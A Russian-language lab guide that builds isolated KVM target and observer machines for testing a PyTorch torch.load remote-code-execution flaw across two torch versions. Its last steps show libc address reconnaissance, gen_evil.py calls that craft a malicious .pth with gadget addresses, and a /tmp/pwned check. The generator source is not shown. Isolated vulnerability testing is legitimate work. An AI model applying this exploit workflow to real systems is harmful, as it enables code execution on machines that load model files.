### Шаг 1. Установка KVM и Virt-Manager на ваш компьютер (хост)

Откройте терминал на вашей основной Ubuntu и выполните команды по порядку.

1. Проверьте, поддерживает ли процессор аппаратную виртуализацию:bash

```shell
egrep -c '(vmx|svm)' /proc/cpuinfo
```

Если вывод больше 0 — всё отлично. (Если 0, нужно включить Intel VT-x или AMD-V в BIOS).

2. Установите пакеты гипервизора и графический интерфейс:bash

```shell
sudo apt update
sudo apt install -y qemu-kvm libvirt-daemon-system libvirt-clients bridge-utils virt-manager
```

3. Добавьте своего пользователя в группы управления ВМ (чтобы запускать их без sudo):bash

```shell
sudo usermod -aG libvirt,kvm $USER
```

Важно: после этой команды перезагрузите компьютер или перелогиньтесь в систему, чтобы права применились.

### Шаг 2. Скачивание установочных образов (ISO)

Скачайте два образа в папку ~/Загрузки (или ~/Downloads):

1. Для машины-цели (vm-target-ubuntu-20.04):
Нужен серверный образ Ubuntu 20.04.6 LTS (Server) — он лёгкий, без графической оболочки и не тратит лишнюю память.
	• Скачать можно с официального архива: https://releases.ubuntu.com/focal/ (файл ubuntu-20.04.6-live-server-amd64.iso).

2. Для машины-наблюдателя (vm-observer-ubuntu-20.04):
Подойдёт любой лёгкий Linux. Мы возьмем тот же образ ubuntu-20.04.6-live-server-amd64.iso.

### Шаг 3. Создание двух виртуальных машин

1. Запустите программу Менеджер виртуальных машин (или в терминале: virt-manager).
2. Нажмите на иконку создания новой ВМ (компьютер со звёздочкой в левом верхнем углу).
3. Выберите Локальный ISO-образ, укажите путь к скачанному ubuntu-20.04.6-live-server-amd64.iso.
4. Задайте ресурсы (для vm-target-ubuntu-20.04):
	• Память (RAM): 4096 МБ (4 ГБ — оптимально для установки и работы PyTorch).
	• Процессоры (CPU): 2.
	• Диск: 25 ГБ (библиотека torch и её зависимости занимают немало места).
5. На последнем шаге создания ВМ (шаг 5 из 5):
	• Задайте имя vm-target-ubuntu-20.04.
	• Обязательно поставьте галочку Проверить конфигурацию перед установкой (Customize configuration before install) и нажмите Готово.
6. В открывшемся окне настроек оборудования (до запуска установки):
	• Перейдите в раздел Диск VirtIO 1 → смените поле Шина диска с VirtIO на SATA → нажмите Применить (это устраняет сбой разметчика curtin).
	• Перейдите в раздел NIC (сетевой адаптер) → снимите галочку Активно → нажмите Применить (чтобы инсталлятор не пытался скачать багованное обновление при запуске).
	• Нажмите Начать установку (зелёная галочка в левом верхнем углу).
7. Пройдите установку Ubuntu 20.04:
	• На шаге разметки диска (Guided storage configuration) убедитесь, что выбран диск /dev/sda, и обязательно снимите галочку (пробелом) с пункта Set up this disk as an LVM group.
	• При создании профиля используйте вымышленные данные для стенда (например, логин lab_student).
	• На шаге настройки SSH отметьте галочкой Install OpenSSH server, чтобы было удобно копировать команды.
	• Дождитесь завершения установки и выберите Reboot Now.
8. Включите сеть обратно после перезагрузки vm-target-ubuntu-20.04: откройте параметры ВМ (иконка с лампочкой) → раздел NIC → поставьте галочку Активно → нажмите Применить (сейчас сеть нужна в режиме NAT по умолчанию, чтобы скачать Python 3.12 и PyTorch).
9. Повторите пункты 2–8 для второй машины с именем vm-observer-ubuntu-20.04 (ей хватит 1024–2048 МБ RAM, 1 CPU и 15 ГБ диска на шине SATA).
Когда обе машины перезагрузятся с включённым сетевым адаптером и вы войдёте в систему, напишите — перейдём к установке Python 3.12 + PyTorch на vm-target-ubuntu-20.04 и настройке полной изоляции сети.



### Шаг 4. Установка uv, Python 3.12 и двух версий PyTorch на vm-target-ubuntu-20.04 (пока есть NAT)

Выполните в терминале vm-target:

1. Установите менеджер uv и скачайте Python 3.12 через него:bash

```shell
curl -LsSf https://astral.sh/uv/install.sh | sh
source $HOME/.local/bin/env
uv python install 3.12
```

2. Создайте рабочие директории для двух версий (2.9.1 и 2.10.0):bash

```shell
sudo mkdir -p /opt/lab_v291 /opt/lab_v2100
sudo chown -R $USER:$USER /opt/lab_v291 /opt/lab_v2100
```

3. Подготовьте Окружение 1 (torch==2.9.1 CPU):bash

```shell
cd /opt/lab_v291
uv init --python 3.12
cat << 'EOF' > /opt/lab_v291/pyproject.toml
[project]
name = "lab-torch-291"
version = "0.1.0"
requires-python = ">=3.12"
dependencies = [
    "torch==2.9.1",
]

[tool.uv.sources]
torch = [
    { index = "pytorch-cpu" },
]

[[tool.uv.index]]
name = "pytorch-cpu"
url = "https://download.pytorch.org/whl/cpu"
explicit = true
EOF
uv sync
```

4. Подготовьте Окружение 2 (torch==2.10.0 CPU):bash

```shell
cd /opt/lab_v2100
uv init --python 3.12
cat << 'EOF' > /opt/lab_v2100/pyproject.toml
[project]
name = "lab-torch-2100"
version = "0.1.0"
requires-python = ">=3.12"
dependencies = [
    "torch==2.10.0",
]

[tool.uv.sources]
torch = [
    { index = "pytorch-cpu" },
]

[[tool.uv.index]]
name = "pytorch-cpu"
url = "https://download.pytorch.org/whl/cpu"
explicit = true
EOF
uv sync
```

5. Создайте скрипт ручной имитации загрузки компонента (run_test.py) в обеих папках:bash

```shell
cat << 'EOF' > /opt/lab_v291/run_test.py
import syslog
import torch

syslog.openlog(ident="LAB_TARGET_COMPONENT", facility=syslog.LOG_USER)
syslog.syslog(syslog.LOG_INFO, f"START manual load: torch=={torch.__version__}")

obj = torch.load("malicious_rce.pth", map_location="cpu", weights_only=True)

syslog.syslog(syslog.LOG_INFO, f"FINISH manual load: torch=={torch.__version__}")
EOF
cp /opt/lab_v291/run_test.py /opt/lab_v2100/run_test.py
```

6. Проверьте локально обе версии (до отключения сети):bash

```shell
/opt/lab_v291/.venv/bin/python -c "import sys, torch; print('Env 1:', sys.version.split()[0], torch.__version__)"
/opt/lab_v2100/.venv/bin/python -c "import sys, torch; print('Env 2:', sys.version.split()[0], torch.__version__)"
```

7. Настройте отправку системного журнала на vm-observer-ubuntu-20.04 (192.168.100.10):bash

```shell
echo "*.* @@192.168.100.10:514" | sudo tee /etc/rsyslog.d/90-lab-forward.conf
```

8. Отключите службу ожидания сети при загрузке 

На обеих ВМ:

```shell
sudo systemctl disable systemd-networkd-wait-online.service
sudo systemctl mask systemd-networkd-wait-online.service
```

### Шаг 5. Настройка приёма логов на vm-observer

Выполните в терминале vm-observer-ubuntu-20.04:

```shell
sudo mkdir -p /var/log/lab_audit
sudo chown syslog:adm /var/log/lab_audit

cat << 'EOF' | sudo tee /etc/rsyslog.d/10-lab-receiver.conf
module(load="imtcp")
input(type="imtcp" port="514")
$template LabFormat,"/var/log/lab_audit/%FROMHOST-IP%.log"
*.* ?LabFormat
EOF
```

### Шаг 6. Сетевая изоляция и лимиты на хосте

Выключите обе машины (sudo poweroff внутри каждой). На основном ПК (хосте) выполните (имена ВМ можно проверить командой virsh list --all):

1. Создайте изолированную внутреннюю сеть lab-isolated (без NAT и шлюза):bash

```shell
cat << 'EOF' > /tmp/lab-isolated.xml
<network>
  <name>lab-isolated</name>
  <bridge name="virbr-lab" stp="on" delay="0"/>
  <ip address="192.168.100.1" netmask="255.255.255.0"/>
</network>
EOF
virsh net-define /tmp/lab-isolated.xml
virsh net-start lab-isolated
virsh net-autostart lab-isolated
```

2. Запретите маршрутизацию через хост:bash

```shell
sudo iptables -I FORWARD -i virbr-lab -j DROP
sudo iptables -I FORWARD -o virbr-lab -j DROP
```

3. Переведите обе ВМ в сеть lab-isolated и отключите общий буфер обмена:
	• В virt-manager для обеих ВМ откройте параметры (иконка с лампочкой) → NIC → выберите источник lab-isolated → Применить (убедитесь, что нет других адаптеров, общих папок Filesystem и проброса USB Host Device).
	• В терминале хоста отключите буфер обмена (подставьте точные имена ваших ВМ из virsh list --all, например vm-target-ubuntu-20.04):bash

```shell
virt-xml vm-target-ubuntu-20.04 --edit --graphics clipboard.copypaste=no
virt-xml vm-observer-ubuntu-20.04 --edit --graphics clipboard.copypaste=no
```

4. Назначьте лимиты памяти и CPU на уровне гипервизора:bash

```shell
virsh setmaxmem vm-target-ubuntu-20.04 4194304 --config
virsh setmem vm-target-ubuntu-20.04 4194304 --config
virsh setvcpus vm-target-ubuntu-20.04 2 --maximum --config
virsh setvcpus vm-target-ubuntu-20.04 2 --config
```

### Шаг 7. Статические IP, проверка изоляции и снятие чистого снимка

Запустите обе ВМ и задайте статические адреса без шлюза (gateway4) и без DNS.

1. На vm-target-ubuntu-20.04 (проверьте имя интерфейса через ip -br link, обычно enp1s0):bash

```shell
sudo nano /etc/netplan/00-installer-config.yaml

network:
  version: 2
  ethernets:
    enp1s0:
      dhcp4: no
      addresses: [192.168.100.20/24]

sudo netplan apply
sudo systemctl restart rsyslog
```

2. На vm-observer-ubuntu-20.04:bash

```shell
sudo nano /etc/netplan/00-installer-config.yaml

network:
  version: 2
  ethernets:
    enp1s0:
      dhcp4: no
      addresses: [192.168.100.10/24]

sudo netplan apply
sudo systemctl restart rsyslog
```

3. Сохраните настройки адаптеров, таблицы маршрутов и доказательство отсутствия внешнего маршрута (на обеих машинах):bash

```shell
ip -br addr > ~/net_adapters.txt
ip route show > ~/routing_table.txt
ip route get 8.8.8.8 2>&1 | tee ~/external_route_check.txt
```

```text
target-user@target-vm:~$ cat net_adapters.txt 
lo               UNKNOWN        127.0.0.1/8 ::1/128 
enp1s0           UP             192.168.100.20/24 fe80::5054:ff:fe1c:43b0/64 
target-user@target-vm:~$ cat routing_table.txt 
192.168.100.0/24 dev enp1s0 proto kernel scope link src 192.168.100.20 
target-user@target-vm:~$ cat external_route_check.txt 
RTNETLINK answers: Network is unreachable
```

(Убедитесь, что в external_route_check.txt записано RTNETLINK answers: Network is unreachable, а в routing_table.txt нет строки default).


### Шаг 8. Подготовка испытаний двух версий


#### Шаг 0 — разведка адресов libc (однократно)

```shell
scp recon.py target-user@192.168.100.20:/opt/lab_v291
```

```shell
PYTHONHASHSEED=0 setarch -R .venv/bin/python recon.py
setcontext 0x7ffff7ca7f20
syscall 0x7ffff7d6b720
_exit 0x7ffff7d36110
```

#### Шаг 1 — калибровка (mark-файл: безопасен, OOB-записей нет)


```shell
python gen_evil.py --mode mark --out evil.pth
scp evil.pth victim.py target-user@192.168.100.20:/opt/lab_v291/
scp evil.pth victim.py target-user@192.168.100.20:/opt/lab_v2100/
```

```shell
PYTHONHASHSEED=0 setarch -R .venv/bin/python victim.py; echo exit=$?

(Triggered internally at /pytorch/torch/csrc/utils/tensor_numpy.cpp:84.)
  cpu = _conversion_method_template(device=torch.device("cpu"))
[report] dp=0x5ce9ec0 SLOT=836006 vptr=0x7fffe1686fe8
exit=0
```

#### Шаг 2 — бой (fight-файл: тот же terminal mode, что в калибровке)

```shell
python gen_evil.py --mode fight --dp 0x5cea080 --slot 835960 \
	--setctx 0x7ffff7ca7f20 --syscall 0x7ffff7d6b720 --exit 0x7ffff7d36110 \
	--out evil.pth
scp evil.pth target-user@192.168.100.20:/opt/lab_v291/
scp evil.pth target-user@192.168.100.20:/opt/lab_v2100/
```

```shell
PYTHONHASHSEED=0 setarch -R .venv/bin/python victim.py; echo exit=$?
ls -l /tmp/pwned
```

#### Victim isolated

```shell
scp victim_isolated.sh target-user@192.168.100.20:/opt/lab_v291/
scp victim_isolated.sh target-user@192.168.100.20:/opt/lab_v2100/
```

#### Good pth

```shell
scp good.pth target-user@192.168.100.20:/opt/lab_v291/
scp good.pth target-user@192.168.100.20:/opt/lab_v2100/
```

```shell
PYTHONHASHSEED=0 setarch -R .venv/bin/python victim.py good.pth; echo exit=$?
```

### Шаг 9. Работа со снимками

Создать чистый снимок

```shell
virsh snapshot-create-as vm-target-ubuntu-20.04 clean-baseline "Clean isolated target with Python 3.12 and torch 2.9.1 + 2.10.0"
virsh snapshot-create-as vm-observer-ubuntu-20.04 clean-baseline "Clean isolated observer"
```

Откат vm-target-ubuntu-20.04 к чистому снимку

```shell
virsh snapshot-revert vm-target-ubuntu-20.04 clean-baseline
```

### Шаг 10. Отслеживание логов

```shell
grep "LAB_TARGET_COMPONENT" /var/log/lab_audit/192.168.100.20.log | tee ~/audit_torch_291.log
```

```shell
grep "LAB_TARGET_COMPONENT" /var/log/lab_audit/192.168.100.20.log | tee ~/audit_torch_2100.log
```
